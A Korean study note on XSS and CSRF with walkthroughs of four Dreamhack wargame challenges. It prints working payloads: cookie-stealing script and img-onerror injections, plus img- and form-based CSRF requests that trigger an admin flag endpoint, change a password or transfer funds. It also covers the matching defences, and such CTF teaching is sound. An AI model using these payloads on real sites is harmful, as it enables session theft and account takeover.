# XSS와 CSRF (+ 드림핵 xss-1, xss-2, csrf-1, csrf-2 풀이)

> 한 줄 요약: 브라우저는 그 사이트의 쿠키를 요청마다 자동으로 붙인다. XSS는 남의 브라우저에서 **내 코드를 실행**시키는 것이고, CSRF는 남의 브라우저가 **내가 고른 요청을 보내게** 만드는 것이다.

| | XSS | CSRF |
|---|---|---|
| 피해자 브라우저에서 일어나는 일 | 공격자의 JS가 실행됨 | 공격자가 고른 요청이 전송됨 |
| 응답을 읽을 수 있나 | 읽을 수 있다 (같은 출처에서 실행) | 못 읽는다. 요청만 보내고 끝 |
| 노리는 것 | 쿠키 탈취, 화면 조작, 무엇이든 | 상태를 바꾸는 기능 (비번 변경, 송금, 삭제) |
| 스크립트 필요 | 필요 | 불필요 (`<img src>`로 충분) |
| 대표 방어 | 출력 이스케이프, CSP, HttpOnly | CSRF 토큰, SameSite, 재인증 |

---

## 1. 공통 배경

### 쿠키 인증
- 로그인하면 서버가 쿠키를 주고, 브라우저는 그 사이트로 가는 **모든 요청에 자동으로** 붙인다.
- 서버는 쿠키만 보고 누가 보낸 요청인지 믿는다. 요청을 **누가 의도했는지**는 모른다 → CSRF의 출발점.
- 쿠키를 **읽을 수 있으면** 그 사람 행세를 할 수 있다 → XSS로 쿠키를 훔치는 이유.

### SOP (동일 출처 정책)
- 출처 = 스킴 + 호스트 + 포트.
- 다른 출처의 응답이나 쿠키를 **읽는 것**은 막는다. 다른 출처로 **요청을 보내는 것**(img, form, 링크)은 막지 않는다.
- XSS는 피해자 사이트 **안에서** 실행돼서 SOP를 안에서 뚫는다. CSRF는 응답을 못 읽어도 요청만 가면 된다.

### 문제 속 봇 (네 문제 공통)
```python
def read_url(url, cookie):
    cookie.update({"domain": "127.0.0.1"})
    driver.get("http://127.0.0.1:8000/")   # 1. 사이트 열기 (쿠키를 심으려면 그 도메인에 있어야 함)
    driver.add_cookie(cookie)                # 2. 특별한 쿠키 심기
    driver.get(url)                          # 3. /vuln?param=내입력 열기
```
1. `/flag` 입력 칸에 param을 써서 POST한다 (입력 칸 앞에 `.../vuln?param=`이 이미 있으니 **값만** 넣는다).
2. 서버가 `urllib.parse.quote(param)`으로 인코딩한 주소를 만든다.
3. 서버 **안에서** 헤드리스 크롬(봇)이 뜬다. 봇의 IP는 `127.0.0.1`이다.
4. 봇이 쿠키를 심고 `/vuln`을 연다. 내 입력이 봇의 브라우저에서 해석된다.
5. 나는 봇의 화면을 볼 수 없다 → 봇 안에서 벌어진 일을 **내가 볼 수 있는 곳으로 옮기는 길**이 필요하다.

### `/memo` = 보관함
```python
memo_text = ""                       # 서버 전체가 공유하는 전역 변수
@app.route("/memo")
def memo():
    memo_text += request.args.get("memo", "") + "\n"
    return render_template("memo.html", memo=memo_text)   # {{ memo }} → 이스케이프됨, 취약점 아님
```
봇이 `/memo?memo=무언가`를 열면 저장되고, 나중에 내가 `/memo`에서 읽는다. 실전에선 공격자 **자기 서버**로 보낸다.

### "good" ≠ 성공
`good`은 봇이 에러 없이 페이지를 열었다는 뜻뿐이다. 아무 글자나 넣어도 뜬다. 성공은 `/memo`나 로그인으로 **직접** 확인한다.

---

## 2. XSS

입력을 HTML/JS에 넣으면서 이스케이프를 빼먹어서, 데이터가 코드로 실행되는 취약점.

| 종류 | 입력이 머무는 곳 | 오늘 문제 |
|---|---|---|
| Stored | 서버 DB. 보는 사람 전원이 당함 | 없음 |
| Reflected | 요청 → **서버 응답에 그대로 반사** | xss-1 |
| DOM-based | 서버 응답엔 없음. **브라우저 JS**가 URL에서 꺼내 페이지에 넣음 | xss-2 |

### sink (입력이 도착하는 곳)가 페이로드를 정한다
| sink | `<script>` 실행 |
|---|---|
| 서버가 응답에 그대로 (`return param`) | 실행됨 |
| `element.innerHTML = 입력` | **실행 안 됨** (HTML 표준). 다른 태그와 이벤트 핸들러는 동작 |
| `document.write(입력)` | 실행됨 |
| `eval(입력)` | 이미 JS |
| Jinja `{{ 입력 }}` | 안전 (자동 이스케이프) |
| Jinja `{{ 입력 \| safe }}` | 실행됨 |

### 이벤트 핸들러
```html
<img src=x onerror="코드">   <!-- 이미지 로딩 실패 → onerror 실행. 범용 -->
<svg onload="코드">
```

### 쿠키 탈취 페이로드 부품
```js
location.href = '/memo?memo=' + encodeURIComponent(document.cookie)
```
- `document.cookie`: 현재 출처의 쿠키 (HttpOnly는 안 보임)
- `encodeURIComponent`: `&` `#` `+`가 URL에서 깨지지 않게
- `location.href = 주소`: 그 주소로 이동 = GET 요청 = 쿼리에 실린 쿠키가 서버에 도착
- 조용히 보내려면 `new Image().src = 주소`

### 방어
- 출력 이스케이프 (`|safe`, `Markup` 금지), `innerHTML` 대신 `textContent`
- CSP로 인라인 스크립트, 이벤트 핸들러 차단
- HttpOnly 쿠키: 막는 게 아니라 **피해를 줄이는** 장치
- 블랙리스트 필터는 약하다

---

## 3. 풀이: xss-1 (Reflected XSS)

**플래그 위치:** 봇 쿠키 `flag`
```python
check_xss(param, {"name": "flag", "value": FLAG.strip()})
```

**취약한 곳:**
```python
@app.route("/vuln")
def vuln():
    return request.args.get("param", "")   # 이스케이프 없이 그대로 응답 (text/html)
```
봇이 받는 응답 자체가 스크립트가 든 HTML → 처음 읽는 순간 실행. `add_cookie`에 `httpOnly`가 없어서 `document.cookie`로 읽힌다.

**페이로드:**
```html
<script>location.href='/memo?memo='+encodeURIComponent(document.cookie)</script>
```
(`<img src=x onerror="...">`도 통한다)

**흐름:** `/flag` 제출 → 봇이 쿠키 심고 `/vuln` 열기 → 스크립트 실행 → `/memo?memo=flag%3DDH%7B...%7D`로 이동 → 내가 `/memo`에서 확인

---

## 4. 풀이: xss-2 (DOM-based XSS)

**서버는 입력을 안 쓴다:**
```python
@app.route("/vuln")
def vuln():
    return render_template("vuln.html")
```

**취약한 곳 (`vuln.html`):**
```html
<div id='vuln'></div>
<script>
  var x = new URLSearchParams(location.search);
  document.getElementById('vuln').innerHTML = x.get('param');
</script>
```
`innerHTML`로 넣은 `<script>`는 실행되지 않는다. xss-1 페이로드를 넣으면 "good"은 뜨지만 `/memo`는 비어 있다.

**페이로드:**
```html
<img src=x onerror="location.href='/memo?memo='+encodeURIComponent(document.cookie)">
```
innerHTML 대입 → `<img>` 생성 → `x` 로딩 실패 → `onerror` 실행 → `/memo`로 이동.
따옴표: 속성값은 `"`, 안쪽 JS 문자열은 `'`.

| | xss-1 | xss-2 |
|---|---|---|
| 종류 | Reflected | DOM-based |
| sink | 서버 `return param` | 브라우저 `innerHTML` |
| 서버 응답에 페이로드 | 보임 | 안 보임 |
| `<script>` | 실행됨 | 실행 안 됨 |
| 통하는 페이로드 | `<script>`, `<img onerror>` | `<img onerror>` |

---

## 5. CSRF

로그인한 피해자의 브라우저가 피해자도 모르게 공격자가 고른 요청을 보내게 만드는 공격. 쿠키가 자동으로 붙으니 서버는 정상 요청으로 받는다.

**성립 조건:**
1. 쿠키(또는 IP 같은 "어디서 왔나")만으로 인증한다
2. 상태를 바꾸는 기능이 있다
3. 요청의 모든 값을 공격자가 미리 알 수 있다 (현재 비번, 토큰 같은 비밀 없음)

```html
<!-- GET: 이미지 태그만으로 요청이 간다. 응답이 이미지가 아니어도 요청은 이미 감 -->
<img src="https://bank.example/transfer?to=attacker&amount=1000">

<!-- POST: 폼 자동 제출 -->
<form action="https://bank.example/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

**방어:**
- CSRF 토큰 (공격자는 응답을 못 읽으니 토큰을 모름)
- SameSite 쿠키 (다른 사이트에서 시작된 요청엔 쿠키 안 붙임. 같은 사이트 안에 HTML을 심을 수 있으면 소용없음)
- 중요한 동작은 재인증 (현재 비번 다시 묻기)
- 상태 변경을 GET으로 하지 않기 (POST만으로는 방어가 아님)
- Origin / Referer 확인 (보조)
- XSS가 있으면 토큰도 읽어 오니 CSRF 방어가 무너진다

---

## 6. 풀이: csrf-1 (스크립트 없이 `<img>`로 관리자 기능 부르기)

**플래그를 내놓는 곳:**
```python
@app.route("/admin/notice_flag")
def admin_notice_flag():
    if request.remote_addr != "127.0.0.1":         # 서버 자신에게서 온 요청만
        return "Access Denied"
    if request.args.get("userid", "") != "admin":  # 사용자가 보낸 값으로 권한 판단
        return "Access Denied 2"
    memo_text += f"[Notice] flag is {FLAG}\n"
    return "Ok"
```
여기서 "신분증"은 쿠키가 아니라 **출발지 IP**다. 봇은 127.0.0.1에서 요청하니 통과한다.

**필터:**
```python
param = request.args.get("param", "").lower()
for _ in ["frame", "script", "on"]:
    param = param.replace(_, "*")
```
| 막히는 것 | 이유 |
|---|---|
| `<script>`, `<iframe>` | 단어가 `*`로 |
| 모든 이벤트 핸들러 | 전부 `on`으로 시작 |
| `location.href` | `location` 안에 `on` → `locati*` |
| 대소문자 섞기 | `.lower()`가 먼저 |
| `scrscriptipt` | `""`가 아니라 `*`로 바꿔서 `scr*ipt` |

스크립트는 못 돌리지만 태그(`<img>`)는 남는다. CSRF엔 그걸로 충분하다.

**페이로드:**
```html
<img src="/admin/notice_flag?userid=admin">
```
**흐름:** `/flag` 제출 → 봇이 `/vuln` 열기 → `<img>`가 127.0.0.1에서 `/admin/notice_flag?userid=admin` 요청 → memo에 플래그 기록 → 내가 `/memo` 확인

**주의:** `src`에 문제 서버의 외부 주소를 쓰면 `remote_addr`가 127.0.0.1이 아닐 수 있다. 상대 경로를 쓴다.

---

## 7. 풀이: csrf-2 (비번 변경 CSRF로 admin 계정 탈취)

**플래그 위치:** admin으로 로그인하면 메인 페이지에 `flag is DH{...}`. admin 비번이 곧 플래그라 모른다.

**봇은 admin이다:**
```python
session_id = os.urandom(16).hex()
session_storage[session_id] = 'admin'
check_csrf(param, {"name": "sessionid", "value": session_id})
```

**취약한 기능:**
```python
@app.route("/change_password")
def change_password():
    pw = request.args.get("pw", "")
    username = session_storage[request.cookies.get('sessionid')]
    users[username] = pw            # 쿠키만 보고, GET으로, 현재 비번도 토큰도 없이 변경
    return 'Done'
```

**페이로드:**
```html
<img src="/change_password?pw=hacked1234">
```
**흐름:** `/flag` 제출 → 봇이 admin 쿠키를 들고 `/change_password?pw=hacked1234` 요청 → admin 비번 변경 → 내가 `/login`에서 `admin` / `hacked1234` 로그인 → 메인 페이지에서 플래그 확인

**주의:**
- 비번도 필터를 거친다. 소문자로 바뀌고 `on`, `script`, `frame`이 `*`로 바뀐다. `Moon77` → `mo*77`. 소문자와 숫자만, 금지 단어 없이 정한다.
- 쿠키 도메인이 `127.0.0.1`이라 상대 경로를 써야 쿠키가 붙는다.

| | csrf-1 | csrf-2 |
|---|---|---|
| 봇의 "신분증" | 출발지 IP | admin 세션 쿠키 |
| 강제로 부르는 기능 | `/admin/notice_flag` | `/change_password` |
| 바뀌는 상태 | memo에 플래그 기록 | admin 비번 변경 |
| 플래그 얻는 법 | `/memo` 읽기 | admin 로그인 |
| 실전 피해 | 관리자 기능 악용 | 계정 탈취 (Account Takeover) |

---

## 8. 함정 모음
| 헷갈리는 생각 | 실제 |
|---|---|
| "good"이 뜨면 성공 | 봇이 페이지를 열었다는 뜻뿐. 직접 확인 |
| `<script>`는 어디서나 실행 | `innerHTML`이면 안 됨 → `<img onerror>` |
| 주소창에 페이로드를 그대로 쳤는데 안 됨 | 쿼리의 `+`는 공백. 직접 테스트할 땐 `%2B` |
| 따옴표 아무거나 | 바깥 `"`, 안쪽 `'` |
| 외부 주소가 안전 | 봇은 127.0.0.1. 상대 경로 사용 |
| CSRF는 응답을 읽어야 함 | 요청이 가기만 하면 됨 |
| HttpOnly면 XSS가 막힘 | 쿠키 읽기만 막음. 스크립트는 여전히 실행 |

## 9. 코드를 열면 이 순서로
1. 플래그가 어디 있나 (쿠키? DB? 로그인 후 페이지? 내부 전용 주소?)
2. 봇(관리자)만 가진 게 뭔가 (쿠키, 세션, IP)
3. 내 입력은 어디로 가나 (sink)
4. 무엇이 막혀 있고 무엇이 안 막혀 있나 (필터)
5. 플래그를 내 손에 쥐는 길 (쿠키 빼내기 = XSS, 기능 부르게 하기 = CSRF, 결과를 어디서 볼까)
